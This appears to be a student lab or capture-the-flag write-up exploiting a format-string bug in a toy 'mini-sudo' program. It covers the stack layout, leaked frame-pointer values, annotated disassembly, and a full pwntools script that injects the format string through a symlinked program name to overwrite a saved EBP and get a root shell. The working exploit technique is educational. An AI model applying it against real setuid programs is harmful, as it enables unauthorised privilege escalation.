## Description
So from the exploit writeup linked in the README, we can see that sudo is vulnerable to argv[0] injection into vulnerable printf. If we inject a format string and use `-D9` to set the value in arg1, we can reach the vulnerable code in the `sudo_debug` function, which executes `vfprintf` using program name as one of the arguments. We can leak addresses from the stack after the call to `vfprintf`. There is a offset of 13 stack values until we run into our first ebp. of `sudo_debug`, which points to the ebp of `print_debug_info`.
```
[ebp0 @ sudo debug]  -> ebp1 -> ebp2 -> ebp3
<10 bytes>
[arg1] > printf "arguments" start here
[arg2]
...
[arg12]
[ebp1 @ print_debug_info]  
....
[ebp2 @ check_system] 
....
uid/gid parameters
[ebp3.. @ start]
```

With the debugging flag set in the arguments, we end up executing three `vfprintf`s on our input. We can use this to show what is happening. 
The first row, we see the intact values before any writes. We can see in the second row, two bytes of ebp2 has been overwritten with a low value. Since this area of the stack is unlikely to have been touched yet, it will be mostly empty  
```
./AAAAAebp1= 0xffc2c838 ebp2= 0xffc2c868 -136711907     : welcome!      
./AAAAAebp1= 0xffc2c838 ebp2= 0xffc20038 25060          : > uid = 1448854406
./AAAAAebp1= 0xffc2c838 ebp2= 0xffc20038 25060          : > gid = 1448854406
$ $  
```

Now when we return to start, the ebp will point to the zeroed region of memory. The check will pass and we will get our shell. 
```
[ebp2 @ low stack memory] 
....
uid/gid parameters
[ebp3.. @ start]
```

We are able to corrupt the EBP to point into a region of memory with null bytes. Since the uid check in `start` uses local variables, it effectively sets the local variables to zero. During the check in `start`, the comparisons will both pass and we will get our shell.   

If we use offset to ebp1 as our write target,  to write a short value at ebp1, which overwrites two lower bytes of ebp2. 
```
0x565564a5:    call    check_system                 ; call helper that fills uid/gid results
0x565564aa:   add     esp, 0x10                     ; stack cleanup after call
0x565564ad:   cmp     dword [ebp-0x14], 0x0        ; compare saved value at var_18 (uid?) to 0
0x565564b1:   jne     0x565564cd                    ; if != 0 jump to error path
0x565564b3:   cmp     dword [ebp-0x10], 0x0        ; compare saved value at var_14 (gid?) to 0
0x565564b7:   jne     0x565564cd                    ; if != 0 jump to error path

0x565564b9:   sub     esp, 0xc                     ; make stack space for call to system
0x565564bc:   lea     eax, [ebx-0x1f49]            ; load address of "/bin/sh" into eax
0x565564c2:   push    eax                          ; push pointer to "/bin/sh"
0x565564c3:   call    system                       ; call system("/bin/sh")
0x565564c8:   add     esp, 0x10                     ; clean up stack after call
0x565564cb:   jmp     0x565564eb                    ; continue normal execution

; -------- error path: not root --------
0x565564cd:   mov     eax, dword [ebx+0x4c]        ; load address of stderr (pointer)
0x565564d3:   mov     eax, dword [eax]             ; dereference to get FILE*
0x565564d5:   push    dword [ebp-0x10]             ; push gid (var_14)  -- arg for fprintf
0x565564d8:   push    dword [ebp-0x14]             ; push uid (var_18)  -- arg for fprintf
0x565564db:   lea     edx, [ebx-0x1f40]            ; load address of format string into edx
0x565564e1:   push    edx                          ; push format string ("Shell is only allowed...")
0x565564e2:   push    eax                          ; push stderr FILE* (stream)
0x565564e3:   call    fprintf                      ; fprintf(stderr, fmt, uid, gid)
0x565564e8:   add     esp, 0x10                     ; cleanup stack after fprintf

```
## Exploit

```python
#!/usr/bin/env python3

from pwn import * 
import os
import sys
from time import sleep 


BIN = '/home/lab05/mini-sudo/sudo'
DEBUG = '-d' in sys.argv
SCRIPT = '''
init-pwndbg
b *main
c
#b *check_system
b *sudo_debug+121
b *start+62

'''
payload = 'AAAAA'
base = 1170
ebp1 = 13
ebp2 = ebp1 + 16

# print out the ebp value. that will be 4 or 5 values in. 
payload += f'ebp1= %{ebp1}$p '
payload += f'ebp2= %{ebp2}$p '

# write to ebp2

payload += f'%{0x18-len(payload)-10}d%{ebp1}$hn'
link = f'./{payload}'

try: 
    os.unlink(link)
    print('deleted link')
except: 
    print('no existing...')
os.symlink(BIN, link)


pty = process.PTY
env = {} 
args = [link, b'-D9']

def launch(): 
    if DEBUG: 
        return gdb.debug(args, gdbscript=SCRIPT, stdin=pty, stdout=pty)
    return process(executable=link, argv=args, env=env, stdin=pty, stdout=pty)

io = launch()
io.interactive()
```
